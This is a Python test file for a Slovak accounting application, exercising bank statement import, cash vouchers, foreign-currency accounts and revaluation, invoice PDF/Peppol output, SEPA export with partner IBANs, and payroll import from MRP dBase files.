    for md, d in (("221", "701"), ("701", "411")):
        C.post(V + "/entries", json={"date": "2026-01-01", "md": md, "d": d, "amount": 1000, "kind": "PS"})
    raw = (ROOT / "sample" / "vypis_camt053_2026-11.xml").read_text(encoding="utf8")
    bal = lambda code, amt: f"<Bal><Tp><CdOrPrtry><Cd>{code}</Cd></CdOrPrtry></Tp><Amt Ccy=\"EUR\">{amt}</Amt><CdtDbtInd>CRDT</CdtDbtInd><Dt><Dt>2026-11-30</Dt></Dt></Bal>"
    acct = "<Acct><Id><IBAN>SK2111000000002900009999</IBAN></Id></Acct>"
    assert acct in raw
    assert C.get(V + "/bank-accounts").json() == [{"id": None, "company_id": cid, "iban": "SK2111000000002900009999", "account": "221", "name": "hlavný účet", "currency": "EUR"}]
    s1 = raw.replace(acct, acct + bal("OPBD", "1000.00") + bal("CLBD", "9617.41"))
    r = C.post(V + "/inbox?filename=vypis11.xml", content=s1.encode()).json()
    assert r["bank"]["ok"] and r["bank"]["account"] == "221" and r["bank"]["ledger_before"] == 1000 and r["bank"]["ledger_after"] == 9617.41
    d = C.get(V + f"/documents/{r['doc_id']}").json()
    assert d["file_name"] == "vypis11.xml" and C.get(V + f"/documents/{d['id']}/file").content == s1.encode()
    assert d["bank"]["ok"] and {e["md"] for e in d["entries"]} | {e["d"] for e in d["entries"]} >= {"221"}
    # výpis z iného IBAN-u: odmietne sa, kým účet nie je medzi bankovými účtami
    other = "<Acct><Id><IBAN>SK6709000000005100000777</IBAN></Id></Acct>"
    s2 = raw.replace(acct, other + bal("OPBD", "500.00") + bal("CLBD", "9117.41")).replace("<ElctrncSeqNb>11<", "<ElctrncSeqNb>12<").replace("12300.00", "12300.01")
    r = C.post(V + "/inbox?filename=druha.xml", content=s2.encode())
    assert r.status_code == 400 and "SK6709000000005100000777" in r.json()["detail"]
    assert C.post(V + "/bank-accounts", json={"iban": "SK67 0900 0000 0051 0000 0777", "account": "221"}).status_code == 400      # 221 už má prvý účet
    assert C.post(V + "/bank-accounts", json={"iban": "SK67 0900 0000 0051 0000 0777", "account": "311"}).status_code == 400
    b = C.post(V + "/bank-accounts", json={"iban": "SK67 0900 0000 0051 0000 0777", "account": "221.2", "name": "SLSP"}).json()
    assert b["iban"] == "SK6709000000005100000777" and len(C.get(V + "/bank-accounts").json()) == 2
    r = C.post(V + "/inbox?filename=druha.xml", content=s2.encode()).json()
    d = C.get(V + f"/documents/{r['doc_id']}").json()
    assert all("221.2" in (e["md"], e["d"]) and "221" not in (e["md"], e["d"]) for e in d["entries"])
    # účet 221.2 v knihách nemá začiatočných 500 z výpisu: rozdiel v začiatočnom aj konečnom stave
    assert not d["bank"]["ok"] and d["bank"]["diff_opening"] == -500 and d["bank"]["diff_closing"] == -499.99
    assert C.delete(V + f"/bank-accounts/{b['id']}").json() == {"ok": True}


def test_cash_vouchers_manual_bank_statement_and_invoice_iban():
    """Nový doklad ručne: príjmový a výdavkový pokladničný doklad s vlastnými radmi a rozdelením DPH, bankový výpis ručne,
    účet na úhradu vystavenej faktúry z bankových účtov firmy."""
    cid = C.post("/api/v1/companies", json={"name": "Pokladňa s. r. o.", "vat_payer": 1, "ic_dph": "SK2020000011", "year": 2044, "iban": "SK3112000000198742637541"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    doc = lambda **k: C.post(V + "/documents", json={"date_issue": "2044-03-05", "post": True, **k})
    # výdavkový: suma s DPH sa rozdelí na základ a daň, úhrada faktúry v hotovosti nesie VS
    v = doc(kind="PD", partner="Pumpa", money={"account": "211", "lines": [{"account": "501", "out": "61,50", "vat_code": "n23b", "text": "PHM"},
                                                                         {"account": "321", "out": 100, "vs": "FA-2044/15"}]}).json()
    assert v["number"] == "VPD2044-0001" and v["status"] == "posted" and v["total"] == 161.5 and v["meta"]["cash"] == "out"
    assert sorted((e["md"], e["d"], e["amount"], e["vat_code"], e["vat_part"], e["ref"]) for e in v["entries"]) == \
        [("321", "211", 100.0, None, None, "204415"), ("343", "211", 11.5, "N23B", "D", None), ("501", "211", 50.0, "N23B", "Z", None)]
    assert all(e["partner"] == "Pumpa" for e in v["entries"])
    # príjmový: tržba v hotovosti s kódom výstupu, vlastný rad
    p = doc(kind="PD", money={"account": "211", "lines": [{"account": "602", "in": 123, "vat_code": "V23", "text": "Tržba"}]}).json()
    assert p["number"] == "PPD2044-0001" and sorted((e["md"], e["d"], e["amount"], e["vat_part"]) for e in p["entries"]) == [("211", "343", 23.0, "D"), ("211", "602", 100.0, "Z")]
    assert doc(kind="PD", money={"account": "211", "lines": [{"account": "602", "in": 5}]}).json()["number"] == "PPD2044-0002"
    vat = C.get(V + "/vat/2044-03").json()["dph"]
    assert vat["deduction"] == 11.5
    # odmietnuté: príjem aj výdaj v jednom doklade, kód vstupu na príjme, samozdanenie, zlý účet, prázdny doklad
    n = len(C.get(V + "/documents?status=").json())
    for bad in ({"account": "211", "lines": [{"account": "602", "in": 5}, {"account": "501", "out": 5}]},
                {"account": "211", "lines": [{"account": "602", "in": 5, "vat_code": "N23"}]},
                {"account": "211", "lines": [{"account": "518", "out": 5, "vat_code": "NEUS23"}]},
                {"account": "221", "lines": [{"account": "501", "out": 5}]},
                {"account": "211", "lines": [{"account": "211", "out": 5}]},
                {"account": "211", "lines": [{"account": "501"}]}):
        assert doc(kind="PD", money=bad).status_code == 400, bad
    assert len(C.get(V + "/documents?status=").json()) == n
    s = {x["kind"]: x["next"] for x in C.get(V + "/series").json()}
    assert {"PPD", "VPD", "PD"} <= set(s)
    from app import ledger
    assert ledger.next_number(cid, "PPD", "2044-04-01") == "PPD2044-0003" and ledger.next_number(cid, "VPD", "2044-04-01") == "VPD2044-0002"
    # bankový výpis ručne: príjmy aj výdaje, účet 221 doplní program, riadky majú vlastné dátumy
    b = doc(kind="BV", ext_number="3/2044", money={"account": "221", "lines": [{"date": "2044-03-02", "account": "311", "in": 500, "vs": "20440001", "partner": "Odberateľ"},
                                                                              {"date": "2044-03-04", "account": "568", "out": 6, "text": "Poplatok"}]}).json()
    assert b["kind"] == "BV" and sorted((e["date"], e["md"], e["d"], e["amount"]) for e in b["entries"]) == [("2044-03-02", "221", "311", 500.0), ("2044-03-04", "568", "221", 6.0)]
    # účet na úhradu faktúry: druhý eurový účet firmy sa dostane do PDF, QR aj Peppol XML; cudzí IBAN sa odmietne
    from pypdf import PdfReader
    import io
    C.post(V + "/bank-accounts", json={"iban": "SK6709000000005100000777", "account": "221.1", "name": "SLSP"})
    assert [x["iban"] for x in C.get(V + "/lookups").json()["bank_accounts"]] == ["SK3112000000198742637541", "SK6709000000005100000777"]
    pid = C.post(V + "/partners", json={"name": "Odberateľ Peppol", "ic_dph": "SK2020000099", "country": "SK"}).json()["id"]
    inv = {"kind": "FV", "partner_id": pid, "date_issue": "2044-03-06", "post": True, "lines": [{"text": "Služba", "price": 100, "vat_code": "V23"}]}
    assert C.post(V + "/invoices", json={**inv, "iban": "SK0000000000000000000000"}).status_code == 400
    assert C.post(V + "/bank-accounts", json={"iban": "SK6809000000005100000777", "account": "221.3"}).status_code == 400       # zlé kontrolné číslo
    f1 = C.post(V + "/invoices", json=inv).json()
    f2 = C.post(V + "/invoices", json={**inv, "iban": "SK67 0900 0000 0051 0000 0777"}).json()
    text = lambda d: PdfReader(io.BytesIO(C.get(V + f"/documents/{d['id']}/invoice.pdf").content)).pages[0].extract_text().replace(" ", "")
    assert "SK3112000000198742637541" in text(f1) and "SK6709000000005100000777" in text(f2) and "SK3112000000198742637541" not in text(f2)
    assert "SK6709000000005100000777" in C.get(V + f"/documents/{f2['id']}/peppol.xml").text and C.get(V + f"/documents/{f2['id']}/qr.svg").status_code == 200


def test_foreign_currency_bank_account_statement_and_revaluation():
    """Devízový účet: výpis v cudzej mene ide na svoj účet 221.x s prepočtom kurzom z predchádzajúceho dňa, úhrada faktúry v mene
    doúčtuje kurzový rozdiel, stavy výpisu sa porovnajú v mene účtu a zostatok sa precení ku dňu závierky."""
    cid = C.post("/api/v1/companies", json={"name": "Devízový účet s. r. o.", "vat_payer": 0, "year": 2045, "iban": "SK3112000000198742637541"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    for d, r in (("2045-03-09", 1.25), ("2045-04-09", 1.0), ("2045-04-11", 2.0), ("2045-12-31", 1.6)):
        C.post("/api/v1/fx/rates", json={"date": d, "currency": "USD", "rate": r})
    C.post(V + "/entries", json={"date": "2045-03-10", "md": "311", "d": "602", "currency": "USD", "fc_amount": 1000, "ref": "20450001", "text": "Faktúra USD"})   # 800 EUR
    stmt = lambda iban, ccy, seq: f"""<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt>
      <Id>{seq}</Id><ElctrncSeqNb>{seq}</ElctrncSeqNb><Acct><Id><IBAN>{iban}</IBAN></Id><Ccy>{ccy}</Ccy></Acct>
      <Bal><Tp><CdOrPrtry><Cd>OPBD</Cd></CdOrPrtry></Tp><Amt Ccy="{ccy}">0.00</Amt><CdtDbtInd>CRDT</CdtDbtInd></Bal>
      <Bal><Tp><CdOrPrtry><Cd>CLBD</Cd></CdOrPrtry></Tp><Amt Ccy="{ccy}">800.00</Amt><CdtDbtInd>CRDT</CdtDbtInd></Bal>
      <Ntry><Amt Ccy="{ccy}">1000.00</Amt><CdtDbtInd>CRDT</CdtDbtInd><BookgDt><Dt>2045-04-10</Dt></BookgDt><NtryDtls><TxDtls><Refs><EndToEndId>/VS20450001</EndToEndId></Refs></TxDtls></NtryDtls></Ntry>
      <Ntry><Amt Ccy="{ccy}">200.00</Amt><CdtDbtInd>DBIT</CdtDbtInd><BookgDt><Dt>2045-04-12</Dt></BookgDt><NtryDtls><TxDtls><RmtInf><Ustrd>poplatok za vedenie účtu</Ustrd></RmtInf></TxDtls></NtryDtls></Ntry>
      </Stmt></BkToCstmrStmt></Document>""".encode()
    usd = "SK6709000000005100000777"
    r = C.post(V + "/inbox?filename=usd.xml", content=stmt(usd, "USD", 1))
    assert r.status_code == 400 and "USD" in r.json()["detail"]                 # devízový účet treba najprv založiť
    assert C.post(V + "/bank-accounts", json={"iban": usd, "account": "221.1", "currency": "usd", "name": "USD účet"}).json()["currency"] == "USD"
    r = C.post(V + "/inbox?filename=eur.xml", content=stmt(usd, "EUR", 1))
    assert r.status_code == 400 and "mene" in r.json()["detail"]                # mena výpisu nesedí s menou účtu
    r = C.post(V + "/inbox?filename=usd.xml", content=stmt(usd, "USD", 1)).json()
    assert r["stats"]["paired"] == 1 and r["stats"]["rule"] == 1 and r["bank"]["ok"] and r["bank"]["currency"] == "USD" and r["bank"]["ledger_after"] == 800
    assert "ešte nepoužila: 568" in C.post(V + f"/documents/{r['doc_id']}/post").json()["needs_confirm"]        # prvý poplatok vo firme: účet sa potvrdí
    d = C.post(V + f"/documents/{r['doc_id']}/post", json={"force": True}).json()
    rows = sorted((e["md"], e["d"], e["amount"], e["fc_amount"]) for e in d["entries"])
    # úhrada 1 000 USD kurzom 1,0 = 1 000 EUR proti pohľadávke 800 EUR: kurzový zisk 200; poplatok 200 USD kurzom 2,0 = 100 EUR
    assert rows == [("221.1", "311", 1000.0, 1000.0), ("311", "663", 200.0, None), ("568", "221.1", 100.0, 200.0)]
    assert not [o for o in C.get(V + "/reports/open-items").json() if o["ref"] == "20450001"]
    # zostatok 800 USD je v knihách 900 EUR; kurzom 1,6 je to 500 EUR: kurzová strata 400 na 563 / 221.1
    fxo = C.get(V + "/fx/open?date=2045-12-31").json()["rows"]
    assert [(p["account"], p["open_fc"], p["open_eur"], p["new_eur"], p["diff"]) for p in fxo] == [("221.1", 800.0, 900.0, 500.0, -400.0)]
    rv = C.post(V + "/fx/revalue?date=2045-12-31").json()
    assert rv["rows"] == 1 and rv["loss"] == 400
    tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance?date_from=2045-01-01&date_to=2045-12-31").json()["rows"]}
    assert tb["221.1"]["ks"] == 500 and tb["563"]["ks"] == 400
    assert C.get(V + "/fx/open?date=2045-12-31").json()["rows"][0]["diff"] == 0
    # ručný výpis devízového účtu: sumy v mene účtu
    b = C.post(V + "/documents", json={"kind": "BV", "date_issue": "2045-04-12", "post": True, "other_year": True,
                                       "money": {"account": "221.1", "lines": [{"account": "568", "out": 20, "text": "Poplatok"}]}}).json()
    assert [(e["md"], e["d"], e["amount"], e["fc_amount"], e["currency"]) for e in b["entries"]] == [("568", "221.1", 10.0, 20.0, "USD")]


def _iban(bban: str, cc: str = "SK") -> str:
    n = int("".join(str(int(ch, 36)) for ch in bban + cc + "00"))
    return f"{cc}{98 - n % 97:02d}{bban}"


def test_cash_desk_in_foreign_currency_and_cash_book():
    """Valutová pokladnica: sumy v mene pokladnice, eurá kurzom z predchádzajúceho dňa, precenenie zostatku; pokladničná kniha
    po dokladoch so zostatkom a s upozornením na záporný stav."""
    cid = C.post("/api/v1/companies", json={"name": "Valuty s. r. o.", "vat_payer": 0, "year": 2046}).json()["id"]
    V = f"/api/v1/c/{cid}"
    for d, r in (("2046-03-09", 1.25), ("2046-04-11", 2.0), ("2046-12-31", 1.6)):
        C.post("/api/v1/fx/rates", json={"date": d, "currency": "USD", "rate": r})
    assert [d["account"] for d in C.get(V + "/cash-desks").json()] == ["211"]
    assert C.post(V + "/cash-desks", json={"account": "311", "currency": "USD"}).status_code == 400
    k = C.post(V + "/cash-desks", json={"account": "211.1", "currency": "usd", "name": "USD pokladnica"}).json()
    assert k["currency"] == "USD" and [d["account"] for d in C.get(V + "/lookups").json()["cash_desks"]] == ["211", "211.1"]
    doc = lambda date, acct, **line: C.post(V + "/documents", json={"kind": "PD", "date_issue": date, "post": True, "money": {"account": acct, "lines": [line]}}).json()
    p = doc("2046-03-10", "211.1", account="602", **{"in": 1000}, text="Tržba USD")
    v = doc("2046-04-12", "211.1", account="501", out=200, text="Nákup USD")
    assert [(e["md"], e["d"], e["amount"], e["fc_amount"], e["currency"]) for e in p["entries"]] == [("211.1", "602", 800.0, 1000.0, "USD")]
    assert [(e["md"], e["d"], e["amount"], e["fc_amount"]) for e in v["entries"]] == [("501", "211.1", 100.0, 200.0)]
    assert C.post(V + "/cash-desks", json={"account": "211.1", "currency": "CZK"}).status_code == 400       # účet už má pohyby
    b = C.get(V + "/reports/cash-book?account=211.1").json()
    assert b["currency"] == "USD" and b["opening"] == 0 and b["total_in"] == 1000 and b["total_out"] == 200 and b["closing"] == 800 and not b["negative"]
    assert [(r["number"], r["in"], r["out"], r["balance"], r["eur_in"], r["eur_out"]) for r in b["rows"]] == \
        [("PPD2046-0001", 1000.0, 0.0, 1000.0, 800.0, 0.0), ("VPD2046-0001", 0.0, 200.0, 800.0, 0.0, 100.0)]
    # 800 USD je v knihách 700 EUR, kurzom 1,6 je to 500 EUR
    fxo = C.get(V + "/fx/open?date=2046-12-31").json()["rows"]
    assert [(x["account"], x["open_fc"], x["open_eur"], x["new_eur"], x["diff"]) for x in fxo] == [("211.1", 800.0, 700.0, 500.0, -200.0)]
    # eurová pokladnica: počiatočný stav z dokladu PS, doklad s DPH je jeden riadok, záporný zostatok sa ohlási
    C.post(V + "/entries", json={"date": "2046-01-01", "md": "211", "d": "701", "amount": 50, "kind": "PS"})
    C.post(V + "/entries", json={"date": "2046-01-01", "md": "701", "d": "411", "amount": 50, "kind": "PS"})
    doc("2046-02-03", "211", account="501", out=80, text="Nákup")
    doc("2046-02-05", "211", account="602", **{"in": 100}, text="Tržba")
    b = C.get(V + "/reports/cash-book?account=211&date_from=2046-01-01&date_to=2046-12-31").json()
    assert b["opening"] == 50 and [(r["in"], r["out"], r["balance"]) for r in b["rows"]] == [(0.0, 80.0, -30.0), (100.0, 0.0, 70.0)]
    assert b["negative"] == ["2046-02-03"] and b["closing"] == 70
    assert C.get(V + "/reports/cash-book?account=211&date_from=2046-02-04&date_to=2046-12-31").json()["opening"] == -30
    x = C.get(V + "/export/cash-book.xlsx?account=211")
    assert x.status_code == 200 and x.content[:2] == b"PK"


def test_issued_invoice_in_foreign_currency():
    """Vystavená faktúra v cudzej mene z formulára: prepočet kurzom z dňa pred dodaním, daň v eurách na faktúre a v Peppol XML,
    opravná faktúra kurzom pôvodnej faktúry."""
    from pypdf import PdfReader
    import io
    usd = _iban("09000000005100000888")
    cid = C.post("/api/v1/companies", json={"name": "Export s. r. o.", "vat_payer": 1, "ic_dph": "SK2020000012", "year": 2046, "iban": "SK3112000000198742637541"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    for d, r in (("2046-05-08", 1.25), ("2046-06-09", 2.0)):
        C.post("/api/v1/fx/rates", json={"date": d, "currency": "USD", "rate": r})
    C.post(V + "/bank-accounts", json={"iban": usd, "account": "221.1", "currency": "USD"})
    pid = C.post(V + "/partners", json={"name": "Customer Inc", "ic_dph": "SK2020000098", "country": "SK"}).json()["id"]
    inv = {"kind": "FV", "partner_id": pid, "date_issue": "2046-05-10", "date_tax": "2046-05-09", "currency": "usd", "iban": usd, "post": True,
           "lines": [{"text": "Consulting", "price": 1000, "vat_code": "V23"}]}
    f = C.post(V + "/invoices", json=inv).json()
    assert f["currency"] == "USD" and f["fx_rate"] == 1.25 and f["total"] == 1230 and f["meta"]["invoice"]["vat_eur"] == 184
    assert f["meta"]["invoice"]["fx"] == {"currency": "USD", "rate": 1.25, "rate_date": "2046-05-08"}
    assert sorted((e["md"], e["d"], e["amount"], e["fc_amount"], e["currency"]) for e in f["entries"]) == [("311", "343", 184.0, 230.0, "USD"), ("311", "602", 800.0, 1000.0, "USD")]
    vat = C.get(V + "/vat/2046-05").json()["dph"]["rows"]
    assert 800 in vat.values() and 184 in vat.values()
    text = PdfReader(io.BytesIO(C.get(V + f"/documents/{f['id']}/invoice.pdf").content)).pages[0].extract_text()
    assert "DPH spolu v EUR" in text and "184,00 EUR" in text and "1 230,00 USD" in text and "08.05.2046" in text and usd in text.replace(" ", "")
    x = C.get(V + f"/documents/{f['id']}/peppol.xml").text
    assert "<cbc:DocumentCurrencyCode>USD</cbc:DocumentCurrencyCode>" in x and "<cbc:TaxCurrencyCode>EUR</cbc:TaxCurrencyCode>" in x
    assert '<cbc:TaxAmount currencyID="EUR">184.00</cbc:TaxAmount>' in x and '<cbc:PayableAmount currencyID="USD">1230.00</cbc:PayableAmount>' in x and usd in x
    assert C.get(V + f"/documents/{f['id']}/qr.svg").status_code == 404                     # QR platba je len v eurách
    # opravná faktúra o mesiac neskôr: kurz pôvodnej faktúry 1,25, nie aktuálnych 2,0
    cn = C.post(V + "/invoices", json={"kind": "FV", "partner_id": pid, "date_issue": "2046-06-10", "currency": "USD", "corrects": f["id"], "post": True,
                                       "lines": [{"text": "Zľava", "qty": -1, "price": 100, "vat_code": "V23"}]}).json()
    assert cn["fx_rate"] == 1.25 and sorted(e["amount"] for e in cn["entries"]) == [18.4, 80.0] and cn["meta"]["invoice"]["vat_eur"] == -18.4
    assert C.post(V + "/invoices", json={"kind": "FV", "partner_id": pid, "date_issue": "2046-06-10", "corrects": f["id"], "lines": [{"text": "x", "qty": -1, "price": 1, "vat_code": "V23"}]}).status_code == 400
    assert C.post(V + "/invoices", json={**inv, "kind": "ZV"}).status_code == 400            # zálohová faktúra v cudzej mene nie je riešená
    assert C.post(V + "/invoices", json={**inv, "currency": "CZK"}).status_code == 400       # účet na úhradu je v inej mene
    # návrh v cudzej mene schválený v Doklady si menu a kurz ponechá
    d = C.post(V + "/invoices", json={**inv, "post": False}).json()
    p = C.post(V + f"/documents/{d['id']}/post").json()
    assert p["currency"] == "USD" and p["fx_rate"] == 1.25 and p["number"].startswith("FV2046") and p["meta"]["invoice"]["iban"] == usd
    assert sorted(e["amount"] for e in p["entries"]) == [184.0, 800.0]


def test_sepa_from_other_account_and_partner_ibans():
    """Príkaz na úhradu z iného eurového účtu firmy; partner s viacerými účtami; účet z faktúry má prednosť a neznámy účet sa ohlási."""
    main_iban, second, p1, p2, p3 = "SK3112000000198742637541", _iban("09000000005100000999"), _iban("11000000002600000111"), _iban("02000000001000000222"), _iban("75000000004000000333")
    cid = C.post("/api/v1/companies", json={"name": "Platiteľ s. r. o.", "vat_payer": 1, "ic_dph": "SK2099999999", "year": 2026, "iban": main_iban}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.post(V + "/bank-accounts", json={"iban": second, "account": "221.1", "name": "druhý účet"})
    pid = C.post(V + "/partners", json={"name": "Dodávateľ dvoch účtov", "ico": "44444444", "iban": p1}).json()["id"]
    assert C.post(V + f"/partners/{pid}/ibans", json={"iban": "SK00 0000"}).status_code == 400
    assert C.post(V + f"/partners/{pid}/ibans", json={"iban": p1}).status_code == 400            # už ho má ako hlavný
    x = C.post(V + f"/partners/{pid}/ibans", json={"iban": p2, "note": "VÚB"}).json()
    other = C.post(V + "/partners", json={"name": "Iný", "ico": "55555555"}).json()["id"]
    assert C.post(V + f"/partners/{other}/ibans", json={"iban": p2}).status_code == 400          # patrí inému partnerovi
    assert [i["iban"] for i in next(p for p in C.get(V + "/lookups").json()["partners"] if p["id"] == pid)["ibans"]] == [p2]
    from app import ledger
    assert ledger.partner_by_iban(cid, p2) == pid and ledger.find_partner(cid, {"iban": p2}) == pid
    C.post(V + "/documents", json={"kind": "FP", "partner_id": pid, "ext_number": "F1", "vs": "2026001", "date_issue": "2026-12-01", "date_due": "2026-12-15", "post": True,
                                   "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]})
    o = next(i for i in C.get(V + "/reports/open-items").json() if i["ref"] == "2026001")
    assert o["ibans"] == [p1, p2] and o["pay_iban"] == p1 and not o["iban_unknown"]
    item = {"account": o["account"], "partner_id": pid, "ref": "2026001"}
    xml = C.post(V + "/export/sepa.xml", json={"date": "2026-12-14", "items": [item]}).text
    assert f"<DbtrAcct><Id><IBAN>{main_iban}</IBAN>" in xml and f"<CdtrAcct><Id><IBAN>{p1}</IBAN>" in xml
    xml = C.post(V + "/export/sepa.xml", json={"date": "2026-12-14", "from_iban": second, "items": [{**item, "iban": p2}]}).text
    assert f"<DbtrAcct><Id><IBAN>{second}</IBAN>" in xml and f"<CdtrAcct><Id><IBAN>{p2}</IBAN>" in xml and main_iban not in xml
    assert C.post(V + "/export/sepa.xml", json={"items": [{**item, "iban": p3}]}).status_code == 400          # účet nepatrí partnerovi
    assert C.post(V + "/export/sepa.xml", json={"from_iban": p3, "items": [item]}).status_code == 400          # účet nepatrí firme
    assert C.get(V + f"/vat/2026-12/payment.xml?from_iban={p3}").status_code == 400
    # Peppol faktúra s iným účtom, než má dodávateľ v adresári: návrh na to upozorní a saldokonto ponúkne účet z faktúry označený ako neznámy
    raw = (ROOT / "sample" / "peppol_faktura_prijata.xml").read_text(encoding="utf8")
    d1 = C.post(V + "/inbox?filename=f1.xml", content=raw.encode()).json()
    assert "IBAN na faktúre" not in (d1["ai_note"] or "")
    known = d1["meta"]["iban"]
    d2 = C.post(V + "/inbox?filename=f2.xml", content=raw.replace(known, p3).replace(f"<cbc:ID>{d1['ext_number']}</cbc:ID>", "<cbc:ID>ZMENENY-1</cbc:ID>").encode()).json()
    assert d2["ext_number"] == "ZMENENY-1" and "IBAN na faktúre" in d2["ai_note"] and p3 in d2["ai_note"]
    C.post(V + f"/documents/{d2['id']}/post")
    o2 = next(i for i in C.get(V + "/reports/open-items").json() if i["doc_number"] == d2["number"])
    assert o2["pay_iban"] == p3 and o2["iban_unknown"] and known in o2["ibans"]
    assert C.delete(V + f"/partners/{pid}/ibans/{x['id']}").json() == {"ok": True}


def _mrp_dbf(rows, year=2047, month=11):
    """Súbor v štruktúre exportu MRP Mzdy do PÚ (map_pu*.dbf, dBase III, CP852). Riadok: (položka, názov, id zamestnanca alebo None
    pre firmu, priezvisko, suma, MD, D, stredisko)."""
    import struct
    fields = [("PREVOD", "C", 1, 0), ("ROK", "N", 4, 0), ("MESIAC", "N", 2, 0), ("POLOZKA", "N", 4, 0), ("NAZOV", "C", 35, 0), ("ID_ZAMEST", "N", 7, 0),
              ("OSCISLO", "C", 7, 0), ("PRIEZVISKO", "C", 20, 0), ("MENO", "C", 15, 0), ("STREDISKO", "C", 10, 0), ("HODNOTA", "N", 13, 2), ("MADSYN", "C", 3, 0),
              ("MADANAL", "C", 3, 0), ("DALSYN", "C", 3, 0), ("DALANAL", "C", 3, 0), ("FIRMA", "L", 1, 0), ("RZZP", "N", 1, 0), ("KOD_MENY", "C", 3, 0), ("STRAVNE", "N", 1, 0)]
    rlen, hlen = 1 + sum(f[2] for f in fields), 32 + 32 * len(fields) + 1
    head = bytes([0x03, 126, 12, 13]) + struct.pack("<IHH", len(rows), hlen, rlen) + bytes(17) + bytes([0x87]) + bytes(2)
    for name, typ, w, dec in fields:
        head += name.encode().ljust(11, b"\0") + typ.encode() + bytes(4) + bytes([w, dec]) + bytes(14)
    body = b""
    for code, name, emp, surname, amount, md, d, center in rows:
        v = {"PREVOD": "N", "ROK": str(year), "MESIAC": str(month), "POLOZKA": str(code), "NAZOV": name, "ID_ZAMEST": str(emp or ""), "OSCISLO": str(emp or "FIRMA"),
             "PRIEZVISKO": surname or "", "MENO": "Jana" if emp else "", "STREDISKO": center or "", "HODNOTA": f"{amount:.2f}", "MADSYN": md[:3], "MADANAL": md[4:],
             "DALSYN": d[:3], "DALANAL": d[4:], "FIRMA": "F" if emp else "T", "KOD_MENY": "EUR"}
        body += b" " + b"".join((v.get(n, "").rjust(w) if t == "N" else v.get(n, "").ljust(w)).encode("cp852") for n, t, w, _ in fields)
    return head + b"\r" + body + b"\x1a"


def test_payroll_from_mrp_export_and_tax_payment_account():
    """Mzdy z MRP: export do PÚ (map_pu*.dbf) dá návrh mzdového dokladu k poslednému dňu mesiaca, 336 sa rozdelí na Sociálnu poisťovňu
    a zdravotné poisťovne, ten istý mesiac sa nenačíta dvakrát, chýbajúce odvody zamestnávateľa a nemzdový účet sú upozornenia.
    Úhrada na účet správcu dane ide podľa predčíslia v IBAN-e na účet dane (preddavky zo závislej činnosti 342)."""
    from app import taxacct
    cid = C.post("/api/v1/companies", json={"name": "Mzdová s. r. o.", "vat_payer": 0, "year": 2047, "iban": "SK3112000000198742637541"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    emp = lambda i, name, gross, np, zp, sp, tax, center=None: [
        (200, "ZÁKLADNÁ MZDA", i, name, gross, "521", "331", center), (800, "NEMOCENSKÉ POISTENIE", i, name, np, "331", "336", center),
        (805, "DÔVERA ZP", i, name, zp, "331", "336", center), (892, "STAROBNÉ POISTENIE", i, name, sp, "331", "336", center),
        (1200, "DAŇ-MESAČNÉ ZÁLOHY", i, name, tax, "331", "342", center)]
    firm = [(800, "NEMOCENSKÉ POISTENIE", None, None, 42.0, "524", "336", None), (805, "DÔVERA ZP", None, None, 330.0, "524", "336", None),
            (892, "STAROBNÉ POISTENIE", None, None, 420.0, "524", "336", None), (896, "URAZOVÉ POISTENIE", None, None, 24.0, "524", "336", None)]
    full = _mrp_dbf(emp(1, "Čerešňová", 2000, 28, 100, 80, 230, "BA") + emp(2, "Šťastný", 1000, 14, 50, 40, 90, "BA") + firm)
    r = C.post(V + "/inbox?filename=map_pu0001.dbf", content=full)
    assert r.status_code == 200, r.text
    d = r.json()
    assert d["kind"] == "MZ" and d["status"] == "proposed" and d["date_issue"] == "2047-11-30" and d["text"] == "Mzdy 11/2047" and d["file_name"] == "map_pu0001.dbf"
    p = d["meta"]["payroll"]
    assert p["period"] == "2047-11" and p["employees"] == 2 and p["net"] == 2368 and p["sp"] == 648 and p["zp"] == 480 and p["tax"] == 320 and p["cost"] == 3816 and not p["warnings"]
    rows = {(e["text"], e["md"], e["d"]): e["amount"] for e in d["entries"]}
    assert rows[("Základná mzda", "521", "331")] == 3000 and rows[("Dôvera ZP - zamestnanci", "331", "336.2")] == 150 and rows[("Dôvera ZP - zamestnávateľ", "524", "336.2")] == 330
    assert rows[("Starobné poistenie - zamestnanci", "331", "336.1")] == 120 and rows[("Urazové poistenie - zamestnávateľ", "524", "336.1")] == 24 and len(rows) == 9
    assert all(e["status"] == "draft" for e in d["entries"]) and {e["center"] for e in d["entries"] if e["md"] == "521"} == {"BA"}
    again = C.post(V + "/inbox?filename=map_pu0001.dbf", content=full)
    assert again.status_code == 400 and d["number"] in again.json()["detail"]
    assert C.post(V + f"/documents/{d['id']}/post").status_code == 200
    tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance?date_from=2047-01-01&date_to=2047-12-31").json()["rows"]}
    assert tb["331"]["ks"] == -2368 and tb["336.1"]["ks"] == -648 and tb["336.2"]["ks"] == -480 and tb["342"]["ks"] == -320
    # export bez odvodov zamestnávateľa (v MRP chýbajú vzorové účty pre organizáciu), po zamestnancoch, s preklepom v účte
    part = _mrp_dbf(emp(1, "Čerešňová", 2000, 28, 100, 80, 230) + [(231, "ODMENA ŽIAKA", 2, "Šťastný", 50, "231", "331", None)], month=12)
    r = C.post(V + "/import/mrp-payroll?filename=map_pu0001.dbf&by_employee=1", content=part).json()
    w = r["meta"]["payroll"]["warnings"]
    assert len(w) == 2 and "odvody zamestnávateľa" in w[0] and "231" in w[1] and r["date_issue"] == "2047-12-31"
    assert any(e["text"] == "Základná mzda - Čerešňová Jana" for e in r["entries"]) and r["ai_note"].startswith("MRP mzdy 12/2047: zamestnanci 2, k výplate 1 612,00")
    # chyby súboru: dva mesiace v jednom exporte, položka bez účtu, súbor inej štruktúry
    bad = _mrp_dbf([(200, "ZÁKLADNÁ MZDA", 1, "A", 100, "521", "331", None)], month=1)[:-1] + _mrp_dbf([(200, "ZÁKLADNÁ MZDA", 1, "A", 100, "521", "331", None)], month=2)[641:]
    import struct
    bad = bad[:4] + struct.pack("<I", 2) + bad[8:]                           # dva záznamy s rôznym mesiacom v jednom súbore
    assert "viac mesiacov" in C.post(V + "/import/mrp-payroll", content=bad).json()["detail"]
